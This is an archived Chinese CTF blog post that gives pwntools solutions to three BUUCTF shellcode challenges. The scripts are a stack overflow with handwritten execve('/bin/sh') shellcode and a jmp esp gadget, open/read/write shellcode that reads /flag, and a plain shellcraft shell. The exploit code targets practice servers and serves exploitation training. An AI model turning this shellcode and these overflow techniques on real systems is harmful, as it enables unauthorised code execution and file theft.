---
title: shellcode例题
author: niyah
blog_name: -NIYAH-
blog_url: http://niyah.cn/
source_url: http://niyah.cn/CTF/shellcode%E4%BE%8B%E9%A2%98
published_at: '2021-03-28'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- BUUCTF
- CTF
- PWN
- C语言
- DASCTF
- Das
- IDA
- IO_FILE
- LLVM
- PWNHUB
- UAF
- kernel
summary: 一直不是很会的一个点 自己构造一下汇编指令 open read write shellcode 程序自己直接会执行输入的 shellcode
license: 版权归原作者所有
content_hash: sha256:4239af094093b0959c5117d6eef29b9393f444a636587e02fdce3984916b448f
---

> **原文标题**：shellcode例题
> **作者 / 博客**：niyah（[-NIYAH-](http://niyah.cn/)）
> **原文链接**：<http://niyah.cn/CTF/shellcode%E4%BE%8B%E9%A2%98>
> **发布日期**：2021-03-28 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

一直不是很会的一个点

## [#](#b0verfl0w) b0verfl0w

自己构造一下汇编指令

```python
#coding=utf-8
from pwn import *
context.arch='i386'
p=remote("node3.buuoj.cn","29624")

shellcode = "\x31\xc9\x31\xd2\x52\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x31\xc0\xb0\x0b\xcd\x80"

gad_get = '''
sub esp,0x28;
call esp
'''
gad_get = asm(gad_get)
jmp_esp=0x08048504
payload=shellcode.ljust(0x20,"\x00")+"bbbb"+p32(jmp_esp)+gad_get

p.sendlineafter("your name?",payload)

p.interactive()
```

## [#](#orw) orw

open read write shellcode

```python
from pwn import *

p = remote('node3.buuoj.cn',25346)

shellcode = shellcraft.open('/flag')
shellcode += shellcraft.read(3,'esp',100)
shellcode += shellcraft.write(1,'esp',100)

shellcode = asm(shellcode)

p.recvuntil('shellcode:')
p.send(shellcode)

p.interactive()
```

## [#](#picoctf_2018_shellcode) PicoCTF_2018_shellcode

程序自己直接会执行输入的 shellcode

![](./images/01.webp)

```python
from pwn import *

p=remote('node3.buuoj.cn',28126)

p.sendline(asm(shellcraft.sh()))
p.interactive()
```
